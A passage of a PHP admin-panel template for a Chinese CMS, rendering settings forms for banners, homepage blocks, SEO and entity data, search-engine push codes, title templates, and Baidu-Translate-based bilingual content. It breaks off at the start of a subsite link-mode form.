            <textarea name="banner_images" rows="3" placeholder="https://www.vdouk.cn/banner1.jpg&#10;https://www.vdouk.cn/banner2.jpg"><?php echo h(cms_setting('banner_images', '')); ?></textarea></div>
          <div class="field"><label class="f">内容声明（悬浮固定在网页底部，滚动时始终可见）</label>
            <textarea name="disclaimer" rows="4"><?php echo h(cms_setting('disclaimer', cms_disclaimer())); ?></textarea></div>
          <div class="field"><label class="f">内容声明展示位置（默认全站展示；不想显示的位置取消勾选即可）</label>
            <div style="display:flex;gap:18px;flex-wrap:wrap;font-size:14px;font-weight:600;color:#334155">
              <?php $dps = cms_disclaimer_pages(); $dpAll = [['home','首页'],['site','分站页'],['category','文章列表页'],['article','文章详情页']]; ?>
              <?php foreach ($dpAll as $dp): ?><label style="display:flex;align-items:center;gap:6px;cursor:pointer"><input type="checkbox" name="dp_pages[]" value="<?php echo $dp[0]; ?>" <?php echo in_array($dp[0], $dps, true) ? 'checked' : ''; ?>> <?php echo $dp[1]; ?></label><?php endforeach; ?>
            </div></div>
          <button class="btn btn-primary" name="save_settings" value="1">保存设置</button>
        </form>
      </div>
    <?php endif; ?>

    <?php if ($page === 'settings-home'): ?>
      <?php if (isset($_GET['saved'])): ?><div class="alert-ok">首页板块配置已保存，前台首页生效。</div><?php endif; ?>
      <div class="card">
        <h3>首页板块配置（第一条：服务卡片 / 数据实力 / 关于我们）</h3>
        <div class="hint" style="margin-bottom:14px">这里只配置首页的<strong>文字内容</strong>；产品、案例、新闻、地区分站、FAQ 会自动读取后台已录入的数据。首页友情链接在此处单独填写，与全站友链互不影响。留空即显示系统自带的示例文案。</div>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="settings_group" value="home">
          <div class="field"><label class="f">核心服务卡片（每行一个，格式：图标|标题|描述）</label>
            <textarea name="home_services" rows="8" placeholder="🏗|网站建设|企业官网 / 站群分站一站式搭建"><?php echo h(cms_setting('home_services', '')); ?></textarea>
            <div class="hint">图标可用 emoji 或 1~2 个汉字；建议 3~6 个，正好一排。留空显示内置示例（网站建设 / 内容运营 / 地区推广 / 询盘获客 / 搜索优化 / 专属服务）。</div></div>
          <div class="field"><label class="f">数据实力条（每行一个，格式：数字|说明）</label>
            <textarea name="home_stats" rows="5" placeholder="10|年行业经验"><?php echo h(cms_setting('home_stats', '')); ?></textarea>
            <div class="hint">例如：10|年行业经验、500+|服务客户。建议 4 个。留空显示内置示例。</div></div>
          <div class="field"><label class="f">关于我们（一段一行，支持多行）</label>
            <textarea name="home_about" rows="5" placeholder="公司简介、优势、服务承诺…"><?php echo h(cms_setting('home_about', '')); ?></textarea>
            <div class="hint">留空显示内置示例文案。</div></div>
          <div class="field"><label class="f">首页友情链接（仅首页显示，与全站友链独立）</label>
            <textarea name="home_friend_links" rows="5" placeholder="兜客AI官网|https://www.vdouk.cn&#10;兜客CMS|https://www.vdouk.cn/cms/"><?php echo h(cms_setting('home_friend_links', '')); ?></textarea>
            <div class="hint">每行一条，格式：<code>名称|网址</code>；网址可省略 https://。首页页脚以小字点号分隔展示，留空则不显示。</div></div>
          <button class="btn btn-primary" name="save_settings" value="1">保存设置</button>
        </form>
      </div>
    <?php endif; ?>

    <?php if ($page === 'settings-seo'): ?>
      <?php if (isset($_GET['saved'])): ?><div class="alert-ok">搜索 / AI 优化设置已保存，前台全站生效。</div><?php endif; ?>
      <div class="card">
        <h3>企业实体信息（AI / GEO 统一实体资料）</h3>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="settings_group" value="seo">
          <div class="field">
            <div class="hint" style="margin-bottom:8px">填一次，全站复用：Organization 结构化数据、llms.txt「企业实体信息」块、标题增强、页面联系信息都从这里取值。站群只需维护这一份。</div>
            <div class="grid3">
              <div class="field"><label class="f">公司全称</label><input type="text" name="entity_full_name" value="<?php echo h(cms_setting('entity_full_name', '')); ?>" placeholder="如：兴业卓辉实业有限公司"></div>
              <div class="field"><label class="f">品牌简称</label><input type="text" name="entity_brand" value="<?php echo h(cms_setting('entity_brand', '')); ?>" placeholder="如：兴业卓辉"></div>
              <div class="field"><label class="f">主营业务（多个用逗号分隔）</label><input type="text" name="entity_business" value="<?php echo h(cms_setting('entity_business', '')); ?>" placeholder="静电环/防静电服/防静电工作鞋"></div>
            </div>
            <div class="grid3">
              <div class="field"><label class="f">服务地区</label><input type="text" name="entity_area" value="<?php echo h(cms_setting('entity_area', '')); ?>" placeholder="如：广东揭阳，惠来|揭西|揭东|榕城"></div>
              <div class="field"><label class="f">联系邮箱</label><input type="text" name="entity_email" value="<?php echo h(cms_setting('entity_email', '')); ?>" placeholder="可留空"></div>
              <div class="field"><label class="f">详细地址</label><input type="text" name="entity_address" value="<?php echo h(cms_setting('entity_address', '')); ?>" placeholder="如：广东省深圳市宝安区xx路"></div>
            </div>
            <div class="field"><label class="f">企业简介（AI 抓取用，建议 80~200 字，写清主营/优势/服务地区）</label>
              <textarea name="entity_intro" rows="3" placeholder="如：兴业卓辉主营静电环、防静电服…，服务广东揭阳…"><?php echo h(cms_setting('entity_intro', '')); ?></textarea></div>
          </div>
          <div class="field" style="margin-top:14px"><label class="f">官网首页 / 教程页 TDK（标题 / 描述 / 关键词）</label>
            <div class="hint" style="margin-bottom:8px">官网首页由落地页模板<b>服务端替换</b>（保存即生效，SEO 完整）；教程页由前台脚本动态应用。留空 = 使用页面当前默认值。CMS 文章/列表等内页 TDK 本就由 CMS 动态生成（文章标题 + 摘要 + 关键词），无需在此填写。</div>
            <div class="grid3">
              <div class="field"><label class="f">官网首页 · 标题（title）</label><input type="text" name="home_title" value="<?php echo h(cms_setting('home_title', '')); ?>" placeholder="留空用页面默认"></div>
              <div class="field"><label class="f">官网首页 · 描述（description）</label><input type="text" name="home_desc" value="<?php echo h(cms_setting('home_desc', '')); ?>" placeholder="留空用页面默认"></div>
              <div class="field"><label class="f">官网首页 · 关键词（keywords，逗号分隔）</label><input type="text" name="home_kw" value="<?php echo h(cms_setting('home_kw', '')); ?>" placeholder="留空用页面默认"></div>
            </div>
            <div class="grid3">
              <div class="field"><label class="f">教程页 · 标题（title）</label><input type="text" name="jc_title" value="<?php echo h(cms_setting('jc_title', '')); ?>" placeholder="留空用页面默认"></div>
              <div class="field"><label class="f">教程页 · 描述（description）</label><input type="text" name="jc_desc" value="<?php echo h(cms_setting('jc_desc', '')); ?>" placeholder="留空用页面默认"></div>
              <div class="field"><label class="f">教程页 · 关键词（keywords，逗号分隔）</label><input type="text" name="jc_kw" value="<?php echo h(cms_setting('jc_kw', '')); ?>" placeholder="留空用页面默认"></div>
            </div>
          </div>
          <div class="field" style="margin-top:14px"><label class="f">搜索平台自动推送代码（填后全站每个页面自动加载，入库保存）</label>
            <div class="grid2">
              <div class="field"><label class="f">百度自动推送（示例见占位提示）</label>
                <textarea name="push_baidu" rows="3" placeholder="<script>(function(){var bp=document.createElement('script');bp.src='//zz.bdstatic.com/linksubmit/push.js';var s=document.getElementsByTagName('script')[0];s.parentNode.insertBefore(bp,s)})();</script>"><?php echo h(cms_setting('push_baidu', '')); ?></textarea></div>
              <div class="field"><label class="f">头条 / 其它搜索推送（把官方给的 JS 粘进来）</label>
                <textarea name="push_toutiao" rows="3" placeholder="<script src='https://sf1-cdn.token.im/toutiao/push.js'></script>"><?php echo h(cms_setting('push_toutiao', '')); ?></textarea></div>
            </div>
            <div class="field"><label class="f">其它头部代码（统计 / 站长验证 / 自定义 meta，原样输出）</label>
              <textarea name="push_other" rows="3" placeholder="如百度统计、站长平台验证 meta 等"><?php echo h(cms_setting('push_other', '')); ?></textarea></div>
            <div class="hint">说明：代码会原样输出在前台每个页面的 <code>&lt;/head&gt;</code> 之前；只填你从各搜索平台官方获取的推送/验证代码即可。</div>
          </div>
          <div class="field" style="margin-top:14px"><label class="f">主动 API 推送（发一篇推一条，收录更快）</label>
            <div class="hint" style="margin-bottom:8px">填好后，后台新建/编辑内容、以及插件通过 API 发布内容时，服务端会立刻把该 URL 提交给搜索平台（无需等蜘蛛来爬）。</div>
            <div class="grid2">
              <div class="field"><label class="f">百度：站点域名</label><input type="text" name="push_baidu_site" value="<?php echo h(cms_setting('push_baidu_site', '')); ?>" placeholder="如 https://www.vdouk.cn"></div>
              <div class="field"><label class="f">百度：推送 token</label><input type="text" name="push_baidu_token" value="<?php echo h(cms_setting('push_baidu_token', '')); ?>" placeholder="百度站长平台-链接提交-API 推送的 token"></div>
            </div>
            <div class="grid2">
              <div class="field"><label class="f">头条：接口地址</label><input type="text" name="push_toutiao_api" value="<?php echo h(cms_setting('push_toutiao_api', '')); ?>" placeholder="从头条搜索资源平台获取的链接提交接口"></div>
              <div class="field"><label class="f">头条：token</label><input type="text" name="push_toutiao_token" value="<?php echo h(cms_setting('push_toutiao_token', '')); ?>" placeholder="可留空（若接口地址已带 token）"></div>
            </div>
            <div class="grid2">
              <div class="field"><label class="f">自定义推送接口（可选）</label><input type="text" name="push_custom_api" value="<?php echo h(cms_setting('push_custom_api', '')); ?>" placeholder="如必应/神马等其它平台接口"></div>
              <div class="field"><label class="f">自定义 token</label><input type="text" name="push_custom_token" value="<?php echo h(cms_setting('push_custom_token', '')); ?>" placeholder="可留空"></div>
            </div>
            <?php $pl = json_decode(cms_setting('push_last_result', '{}'), true); ?>
            <div class="hint">上次推送：<?php echo h(cms_setting('push_last_time', '暂无记录')); ?>
              <?php if (!empty($pl['detail'])): ?>｜<?php foreach ($pl['detail'] as $d): echo h($d['name'] . '：' . ($d['ok'] ? '成功' : '失败') . ' ' . mb_substr((string)$d['msg'], 0, 40)); endforeach; endif; ?>
              <?php if (isset($_GET['pushed'])): ?>｜<b style="color:#16a34a">已提交首页/新闻页推送</b><?php endif; ?>
              <a class="btn btn-line btn-sm" style="margin-left:8px" href="admin.php?page=settings-seo&amp;push_home=1&amp;csrf=<?php echo csrf_token(); ?>" onclick="return confirm('将首页和新闻列表页 URL 推送给已配置的搜索平台，确认继续？')">推送首页 / 新闻页</a>
            </div>
          </div>
          <div class="field" style="margin-top:14px">
            <label style="display:flex;align-items:center;gap:8px;font-weight:600;color:#334155">
              <input type="checkbox" name="seo_show_updatetime" <?php echo cms_setting('seo_show_updatetime', '0') === '1' ? 'checked' : ''; ?>>
              正文末尾自动追加可见的「更新时间：xxxx-xx-xx xx:xx:xx」（AI 判断内容时效）
            </label>
          </div>
          <button class="btn btn-primary" name="save_settings" value="1">保存设置</button>
        </form>
      </div>
    <?php endif; ?>
    <?php if ($page === 'settings-tdk'): ?>
      <?php if (isset($_GET['saved'])): ?><div class="alert-ok">TDK 搜索优化设置已保存，前台全站生效。</div><?php endif; ?>
      <div class="card">
        <h3>TDK / 搜索优化设置（标题与描述模板）</h3>
        <?php $__legacyTpl = trim((string)cms_setting('seo_title_suffix_tpl', '')); if ($__legacyTpl !== ''): ?>
        <div class="alert-ok" style="background:#fef2f2;border-color:#fecaca;color:#b91c1c;margin-bottom:12px">
          检测到旧版遗留标题后缀模板（<code><?php echo h($__legacyTpl); ?></code>）。
          旧模板缺少业务词、且会重复堆砌地名，前台已不再使用它；点下方「保存设置」即可彻底清除。
        </div>
        <?php endif; ?>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="settings_group" value="tdk">
          <label style="display:flex;align-items:center;gap:8px;font-weight:600;color:#334155;margin-bottom:8px">
            <input type="checkbox" name="seo_title_suffix_on" <?php echo cms_setting('seo_title_suffix_on', '0') === '1' ? 'checked' : ''; ?>>
            开启「标题增强」（生成 TDK 标题 + toutiao-title / bytedance 时间标记，利于 AI 搜索与头条收录）
          </label>
          <div class="grid2">
            <div class="field"><label class="f">主体类型词（厂家 / 公司 / 服务商）</label><input type="text" name="seo_entity_type" value="<?php echo h(cms_setting('seo_entity_type', '')); ?>" placeholder="厂家"></div>
            <div class="field"><label class="f">标题最大长度（汉字，0=不限制）</label><input type="text" name="seo_title_maxlen" value="<?php echo h(cms_setting('seo_title_maxlen', '80')); ?>" placeholder="80"></div>
          </div>
          <div class="field" style="margin-top:12px"><label class="f">分站首页 / 默认 标题模板</label>
            <div class="hint">点击下方变量可插入到光标处；也可点「预设」一键填入。模板含 <code>{{title}}</code> 时按完整模板生成（不再自动追加原标题）。</div>
            <div style="margin-bottom:6px">
              <button type="button" class="btn btn-sm" onclick="dkPreset('home')">预设：分站首页</button>
              <button type="button" class="btn btn-sm" onclick="dkPreset('cat')">预设：栏目页</button>
              <button type="button" class="btn btn-sm" onclick="dkPreset('art')">预设：详情页</button>
            </div>
            <textarea id="seo_title_tpl" name="seo_title_tpl" rows="2" onfocus="dkTdkFocusEl(this)" placeholder="{{area}}{{biz1}}{{type}}_{{area}}{{biz2}}/{{biz3}}/{{biz1}}{{type}}_{{brand}}服务{{area_path}}{{subs}}(更新时间：{{time_d}})"><?php echo h(cms_setting('seo_title_tpl', '')); ?></textarea>
          </div>
          <div class="field" style="margin-top:12px"><label class="f">栏目页 标题模板</label>
            <textarea id="seo_title_tpl_cat" name="seo_title_tpl_cat" rows="2" onfocus="dkTdkFocusEl(this)" placeholder="{{area}}{{title}}_{{biz1}}价格/{{biz2}}/{{biz1}}{{type}}_{{brand}}(更新时间：{{time_d}})"><?php echo h(cms_setting('seo_title_tpl_cat', '')); ?></textarea>
          </div>
          <div class="field" style="margin-top:12px"><label class="f">详情页 标题模板</label>
            <textarea id="seo_title_tpl_art" name="seo_title_tpl_art" rows="2" onfocus="dkTdkFocusEl(this)" placeholder="{{title}}_{{area}}{{biz1}}_{{brand}}服务{{area_path}}(更新时间：{{time_d}})"><?php echo h(cms_setting('seo_title_tpl_art', '')); ?></textarea>
          </div>
          <div class="field" style="margin-top:12px"><label class="f">描述（description）模板</label>
            <label style="display:inline-flex;align-items:center;gap:6px;margin-bottom:6px"><input type="checkbox" name="seo_desc_on" <?php echo cms_setting('seo_desc_on', '0') === '1' ? 'checked' : ''; ?>> 开启描述模板（留空则不覆盖原描述）</label>
            <textarea id="seo_desc_tpl" name="seo_desc_tpl" rows="2" onfocus="dkTdkFocusEl(this)" placeholder="{{brand}}主营业务{{biz1}}/{{biz2}}/{{biz3}}，服务地区覆盖{{area_path}}{{subs}}，联系方式：{{tel}}，联系人：{{con}}。"><?php echo h(cms_setting('seo_desc_tpl', '')); ?></textarea>
          </div>
          <div class="field" style="margin-top:12px"><label class="f">可用变量（点击插入到光标处）</label>
            <?php
            // v2026.10.20：①变量值改用单引号拼进 onclick（原来用 json_encode，它输出的双引号会提前闭合
            //   HTML 属性，属性值被截断成半句 JS，点击时直接语法错误、页面上毫无反应）。
            //   ②每个变量补中文含义（按钮内 + 悬停 title），不再只靠底部一行密排说明。
            //   ⚠ 本段是 PHP 单行注释：注释文字里绝对不要书写 PHP 起止标签的字符组合，
            //     否则会被 PHP 当成真正的标签而提前退出 PHP 模式，后方的数组定义会原样输出成 HTML。
            $dkTdkVars = [
                '{{title}}'     => '页面标题',
                '{{site_name}}' => '站点名',
                '{{company}}'   => '公司全称',
                '{{area}}'      => '地区（区县）',
                '{{area_path}}' => '市+区县',
                '{{city}}'      => '城市',
                '{{prov}}'      => '省份',
                '{{district}}'  => '区县',
                '{{biz}}'       => '主营词1',
                '{{biz1}}'      => '主营词1',
                '{{biz2}}'      => '主营词2',
                '{{biz3}}'      => '主营词3',
                '{{type}}'      => '主体类型',
                '{{brand}}'     => '品牌名',
                '{{subs}}'      => '兄弟区县',
                '{{subs5}}'     => '兄弟区县(5)',
                '{{time}}'      => '更新时间',
                '{{time_d}}'    => '更新日期',
                '{{tel}}'       => '电话',
                '{{con}}'       => '联系人',
            ];
            ?>
            <div style="margin-bottom:8px">
              <?php foreach ($dkTdkVars as $c => $lab): ?>
                <span style="display:inline-flex;align-items:center;gap:5px;padding:3px 9px;margin:3px 4px 3px 0;background:#eef4ff;border:1px solid #dbe6ff;border-radius:999px;cursor:pointer;font-size:12px;user-select:none" title="<?php echo h($lab); ?>：点击插入到光标处" onclick="dkInsertTpl('<?php echo h($c); ?>')"><b style="color:#1d4ed8;font-weight:600"><?php echo h($c); ?></b><i style="color:#64748b;font-style:normal;font-size:11px"><?php echo h($lab); ?></i></span>
              <?php endforeach; ?>
            </div>
            <div class="hint" style="line-height:1.95">
              <b>怎么用：</b>先点一下要编辑的模板框（光标停在想插入的位置），再点上面的变量，变量会自动插到光标处（插入后该框会闪一下蓝边）。<br>
              <b>地区：</b>{{prov}} 省 · {{city}} 市 · {{district}} 区县 · {{area}} 地区（优先用区县，没有则用市/省）· {{area_path}} 市+区县（如「白山靖宇」）<br>
              <b>业务：</b>{{biz1}}/{{biz2}}/{{biz3}} 主营业务第 1~3 个词（取「设置 → 企业实体信息 → 主营业务」，按逗号/顿号/斜杠拆词；{{biz}} 等同 {{biz1}}）· {{type}} 主体类型词（厂家/公司/服务商，在上方填写）<br>
              <b>品牌：</b>{{brand}} 品牌简称（默认取「企业实体信息 → 品牌简称」，未填则用公司全称）· {{company}} 公司全称 · {{site_name}} 当前分站名<br>
              <b>范围：</b>{{subs}} / {{subs5}} 同市兄弟区县，最多 5 个，自动带「|」前缀（如「|浑江|江源|抚松|长白|临江」）<br>
              <b>时间：</b>{{time_d}} 只有日期（如 2026-10-20，<b>标题里建议用这个</b>）· {{time}} 到时分<br>
              <b>联系：</b>{{tel}} 电话 · {{con}} 联系人
            </div>
          </div>
          <button class="btn btn-primary" name="save_settings" value="1">保存设置</button>
        </form>
      </div>
    <?php endif; ?>


    <?php if ($page === 'settings-lang'): ?>
      <?php if (isset($_GET['saved'])): ?><div class="alert-ok">多语言设置已保存。</div><?php endif; ?>
      <div class="card">
        <h3>多语言设置（v2026.09.29 中英文切换）</h3>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="settings_group" value="sys">
          <input type="hidden" name="lang_form" value="1">
          <input type="hidden" name="settings_page" value="settings-lang">
          <?php $le = cms_lang_enabled(); $ld = cms_lang_default(); ?>
          <div class="field">
            <label class="f">启用语言（保存后前台立即生效）</label>
            <div style="display:flex;gap:14px;flex-wrap:wrap;margin-top:8px">
              <label style="display:flex;gap:8px;align-items:center;padding:12px 16px;border:2px solid <?php echo $le === 'zh' ? '#2563eb' : '#e2e8f0'; ?>;border-radius:12px;background:<?php echo $le === 'zh' ? '#eff6ff' : '#f8fafc'; ?>;cursor:pointer;flex:1 1 220px;max-width:320px">
                <input type="radio" name="lang_enabled" value="zh" <?php echo $le === 'zh' ? 'checked' : ''; ?> onchange="dkLangOpt(this)">
                <span style="line-height:1.6"><b>仅中文</b><br><span class="muted" style="font-weight:400">全站只显示中文，无切换按钮</span></span>
              </label>
              <label style="display:flex;gap:8px;align-items:center;padding:12px 16px;border:2px solid <?php echo $le === 'en' ? '#2563eb' : '#e2e8f0'; ?>;border-radius:12px;background:<?php echo $le === 'en' ? '#eff6ff' : '#f8fafc'; ?>;cursor:pointer;flex:1 1 220px;max-width:320px">
                <input type="radio" name="lang_enabled" value="en" <?php echo $le === 'en' ? 'checked' : ''; ?> onchange="dkLangOpt(this)">
                <span style="line-height:1.6"><b>仅英文</b><br><span class="muted" style="font-weight:400">全站只显示英文（无英文内容时回退中文）</span></span>
              </label>
              <label style="display:flex;gap:8px;align-items:center;padding:12px 16px;border:2px solid <?php echo $le === 'both' ? '#2563eb' : '#e2e8f0'; ?>;border-radius:12px;background:<?php echo $le === 'both' ? '#eff6ff' : '#f8fafc'; ?>;cursor:pointer;flex:1 1 220px;max-width:320px">
                <input type="radio" name="lang_enabled" value="both" <?php echo $le === 'both' ? 'checked' : ''; ?> onchange="dkLangOpt(this)">
                <span style="line-height:1.6"><b>中英双语</b><br><span class="muted" style="font-weight:400">前台显示「中文 / EN」切换按钮</span></span>
              </label>
            </div>
          </div>
          <div class="field">
            <label class="f">默认语言（仅决定「首访自动跳转」的方向，不改变地址与语言的对应关系）</label>
            <div style="display:flex;gap:14px;margin-top:8px;flex-wrap:wrap">
              <label style="display:flex;gap:8px;align-items:center;cursor:pointer"><input type="radio" name="lang_default" value="zh" <?php echo $ld === 'zh' ? 'checked' : ''; ?>> 中文为主语言（推荐）：英文浏览器访客自动进入 /en/</label>
              <label style="display:flex;gap:8px;align-items:center;cursor:pointer"><input type="radio" name="lang_default" value="en" <?php echo $ld === 'en' ? 'checked' : ''; ?>> 英文为主语言：不做自动跳转，访客先看到中文首页</label>
            </div>
          </div>
          <div class="hint" style="margin-bottom:10px">
            说明：① <b>地址与语言是固定对应的</b>：中文站 = 主域根目录 <code>/</code>（官网落地页也在这里），英文站 = <code>/en/</code> 路径前缀（如 <code>/en/news</code>）。同一个地址永远对应同一种语言，搜索引擎收录互不干扰；<br>
            ② 内容双语 = 在文章编辑里填写「英文标题 / 英文摘要 / 英文正文」，某项没填时英文模式自动回退显示中文，不会空白；栏目名 / 站点名 / 友链名的英文用下方「一键翻译」补齐；
            ③ 框架文案（导航、页脚、联系我们等）由系统自动对照；④ 也可用 API 发布双语文章（字段 title_en / summary_en / content_en）。
          </div>
          <div class="field" style="border-top:1px dashed #e2e8f0;padding-top:14px;margin-top:4px">
            <label class="f">🌐 百度翻译 API（内容自动机翻用；不填则不做机翻，英文模式回退显示中文）</label>
            <div style="display:flex;gap:10px;flex-wrap:wrap;margin-top:8px">
              <div style="flex:1 1 200px;max-width:320px"><label class="muted" style="font-size:11px;display:block;margin-bottom:4px">APP ID</label>
                <input type="text" name="fanyi_appid" value="<?php echo h(cms_setting('fanyi_appid', '')); ?>" placeholder="百度翻译开放平台的 APP ID"></div>
              <div style="flex:1 1 240px;max-width:380px"><label class="muted" style="font-size:11px;display:block;margin-bottom:4px">密钥</label>
                <input type="text" name="fanyi_key" value="<?php echo h(cms_setting('fanyi_key', '')); ?>" placeholder="百度翻译开放平台的密钥"></div>
            </div>
            <?php $__fc = cms_fanyi_conf(); ?>
            <div class="hint" style="margin-top:6px">
              申请方式：百度翻译开放平台 fanyi-api.baidu.com → 注册认证 → 管理控制台开通「通用文本翻译」（标准版含约 200 万字符免费额度，实际以控制台「我的服务 → 通用文本翻译」的剩余额度为准；同一段内容只翻译扣费一次，结果永久缓存在本站数据库）。<br>
              当前状态：<b><?php echo $__fc ? ('已配置（APP ID 尾号 ' . h(substr($__fc['appid'], -5)) . '）') : '未配置'; ?></b>；
              凭据保存在本站数据库中（随站点走，不进代码包）；机翻只在「站点启用英文 + 已配置凭据」时工作，同一段内容只翻译扣费一次（结果永久缓存）。
            </div>
          </div>
          <div class="field" style="border-top:1px dashed #e2e8f0;padding-top:14px;margin-top:4px">
            <?php
            // v2026.09.29：翻译进度可视化——已翻 / 跳过（机翻失败占位）/ 未翻，补翻循环中实时刷新
            $__tTotal = intval($pdo->query("SELECT COUNT(*) FROM articles WHERE title<>'' AND type<>'page'")->fetchColumn());
            $__tDone = intval($pdo->query("SELECT COUNT(*) FROM articles WHERE title_en<>'' AND title_en<>title AND title<>''")->fetchColumn());
            $__tSkip = intval($pdo->query("SELECT COUNT(*) FROM articles WHERE title_en<>'' AND title_en=title")->fetchColumn());
            $__tTodo = max(0, $__tTotal - $__tDone - $__tSkip);
            $__tPct = $__tTotal > 0 ? round(($__tDone + $__tSkip) / $__tTotal * 100) : 100;
            ?>
            <label class="f">📊 翻译进度（全部存量内容，实时更新）</label>
            <div style="margin-top:8px">
              <div style="height:10px;background:#e2e8f0;border-radius:6px;overflow:hidden">
                <div id="dkTProgBar" style="height:100%;width:<?php echo $__tPct; ?>%;background:linear-gradient(90deg,#2563eb,#22c55e);transition:width .3s"></div>
              </div>
              <div style="display:flex;gap:16px;flex-wrap:wrap;margin-top:8px;font-size:12.5px;color:#475569">
                <span>总内容 <b><?php echo $__tTotal; ?></b> 篇</span>
                <span style="color:#16a34a">✅ 已翻 <b id="dkTDone"><?php echo $__tDone; ?></b> 篇</span>
                <span style="color:#d97706">⚠ 跳过 <b id="dkTSkip"><?php echo $__tSkip; ?></b> 篇</span>
                <span style="color:#64748b">未翻 <b id="dkTTodo"><?php echo $__tTodo; ?></b> 篇</span>
                <span>完成率 <b id="dkTPct"><?php echo $__tPct; ?>%</b></span>
              </div>
              <div class="hint" style="margin-top:4px">「跳过」= 机翻当时失败被占位（英文模式仍回退显示中文），点下方补翻按钮不会重试；需要重试的话清除该篇的英文标题后重新补翻。每篇文章在「文章管理」列表有 EN 状态列。</div>
            </div>
          </div>
          <div class="field" style="border-top:1px dashed #e2e8f0;padding-top:14px;margin-top:4px">
            <label style="display:flex;align-items:center;gap:8px;font-weight:600;color:#334155">
              <input type="checkbox" name="lang_auto_redirect" value="1" <?php echo cms_setting('lang_auto_redirect', '0') === '1' ? 'checked' : ''; ?>>
              访客首次打开时按浏览器语言自动跳转（英文浏览器 → /en/）
            </label>
            <div class="hint" style="margin-top:6px">只对真人浏览器生效，搜索引擎爬虫一律不跳（避免中文页被抓成英文）。关闭时访客一律先看到中文首页 <code>/</code>，可手动点右上角「中文 / EN」切换。英文版地址统一为 <code>/en/…</code> 路径前缀。</div>
          </div>
          <div class="field" style="border-top:1px dashed #e2e8f0;padding-top:14px;margin-top:4px">
            <label class="f">🌐 存量内容一键补翻</label>
            <div style="display:flex;gap:10px;align-items:center;flex-wrap:wrap;margin-top:8px">
              <button type="button" class="btn btn-line" id="dkFanyiBtn" onclick="dkFanyiRun()">翻译缺失的英文标题 / 摘要 / 正文</button>
              <span class="muted" id="dkFanyiStat">以后新保存 / API 发布的文章会自动翻译；存量文章点这里逐篇补齐（限流原因每次 2 篇，自动循环到全部完成）</span>
            </div>
          </div>
          <div class="field" style="border-top:1px dashed #e2e8f0;padding-top:14px;margin-top:4px">
            <label class="f">🏷️ 站点信息 / 栏目名 / 友链名一键翻译</label>
            <div style="display:flex;gap:10px;align-items:center;flex-wrap:wrap;margin-top:8px">
              <button type="button" class="btn btn-line" id="dkFanyiMetaBtn" onclick="dkFanyiMetaRun()">翻译缺失的英文名称</button>
              <span class="muted" id="dkFanyiMetaStat">把导航栏目名、站点名、友链名批量机翻成英文（此前只有文章有英文，导航/面包屑/页脚切英文后仍是中文）</span>
            </div>
          </div>
          <button class="btn btn-primary" name="save_settings" value="1">保存设置</button>
          <script>
          function dkFanyiMetaRun() {
            var b = document.getElementById('dkFanyiMetaBtn'), s = document.getElementById('dkFanyiMetaStat');
            if (b.dataset.busy) return; b.dataset.busy = '1'; b.disabled = true;
            var step = function() {
              fetch('admin.php?do=fanyi_meta&csrf=<?php echo csrf_token(); ?>', {credentials: 'same-origin'}).then(function(r) { return r.json(); }).then(function(j) {
                if (!j.ok) { s.textContent = '失败：' + (j.msg || '未知'); b.dataset.busy = ''; b.disabled = false; return; }
                s.textContent = '本次翻译 ' + j.done + ' 条，剩余 ' + j.remaining + ' 条…';
                if (j.remaining > 0) { setTimeout(step, 800); } else { s.textContent = '✅ 名称全部翻译完成'; b.dataset.busy = ''; b.disabled = false; }
              }).catch(function(e) { s.textContent = '网络异常，请重试'; b.dataset.busy = ''; b.disabled = false; });
            };
            step();
          }
          function dkFanyiRun() {
            var b = document.getElementById('dkFanyiBtn'), s = document.getElementById('dkFanyiStat');
            if (b.dataset.busy) return; b.dataset.busy = '1'; b.disabled = true;
            // v2026.09.29：每次循环同步刷新上方「翻译进度」统计条
            var upd = function(st) {
              if (!st) return;
              var pct = st.total > 0 ? Math.round((st.translated + st.skipped) / st.total * 100) : 100;
              var bar = document.getElementById('dkTProgBar');
              if (bar) bar.style.width = pct + '%';
              var set = function(id, v) { var el = document.getElementById(id); if (el) el.textContent = v; };
              set('dkTDone', st.translated); set('dkTSkip', st.skipped);
              set('dkTTodo', Math.max(0, st.total - st.translated - st.skipped)); set('dkTPct', pct + '%');
            };
            var step = function() {
              fetch('admin.php?do=fanyi_batch&csrf=<?php echo csrf_token(); ?>', {credentials: 'same-origin'}).then(function(r) { return r.json(); }).then(function(j) {
                if (!j.ok) { s.textContent = '失败：' + (j.msg || '未知'); b.dataset.busy = ''; b.disabled = false; return; }
                upd(j.stats);
                s.textContent = '本次翻译 ' + j.done + ' 篇，剩余 ' + j.remaining + ' 篇…（长文翻译较慢，请保持页面打开）';
                if (j.remaining > 0) { setTimeout(step, 800); } else { s.textContent = '✅ 全部补翻完成'; b.dataset.busy = ''; b.disabled = false; }
              }).catch(function(e) { s.textContent = '网络异常，请重试'; b.dataset.busy = ''; b.disabled = false; });
            };
            step();
          }
          </script>
          <script>
            function dkLangOpt() {
              var r = document.querySelector('input[name=lang_enabled]:checked');
              var v = r ? r.value : 'zh';
              document.querySelectorAll('input[name=lang_enabled]').forEach(function(el) {
                var box = el.closest('label');
                if (box) { box.style.borderColor = (el.value === v) ? '#2563eb' : '#e2e8f0'; box.style.background = (el.value === v) ? '#eff6ff' : '#f8fafc'; }
              });
            }
          </script>
        </form>
      </div>
    <?php endif; ?>

    <?php if ($page === 'settings-mode'): ?>
      <?php if (isset($_GET['saved'])): ?><div class="alert-ok">分站链接模式已保存。</div><?php endif; ?>
      <div class="card">
        <h3>分站链接模式（v2026.09.19）</h3>
        <form method="post"><?php echo csrf_field(); ?>
          <input type="hidden" name="settings_group" value="sys">
          <input type="hidden" name="wildcard_form" value="1">
          <input type="hidden" name="settings_page" value="settings-mode">
          <?php
            $wcOn = cms_wildcard_on();
            $wcRoot = cms_wildcard_root();
            $wcRootInput = trim((string)cms_setting('wildcard_root', ''));
            $wcMode = $wcOn ? 'wild' : 'path';   // 已保存（当前生效）的模式
            // 示例路径名统一用短而好懂的 beijingshi（原来取第一个分站，出现形如
            // aomentebiexingzhengqu-luhuan-shengfangjigetangqu 的超长后缀，用户看不懂）
            $wcSample = 'beijingshi';
          ?>
          <div class="field">
            <label class="f">分站链接模式（二选一，保存后立即全站生效）</label>
            <div style="display:flex;gap:14px;flex-wrap:wrap;margin-top:8px">
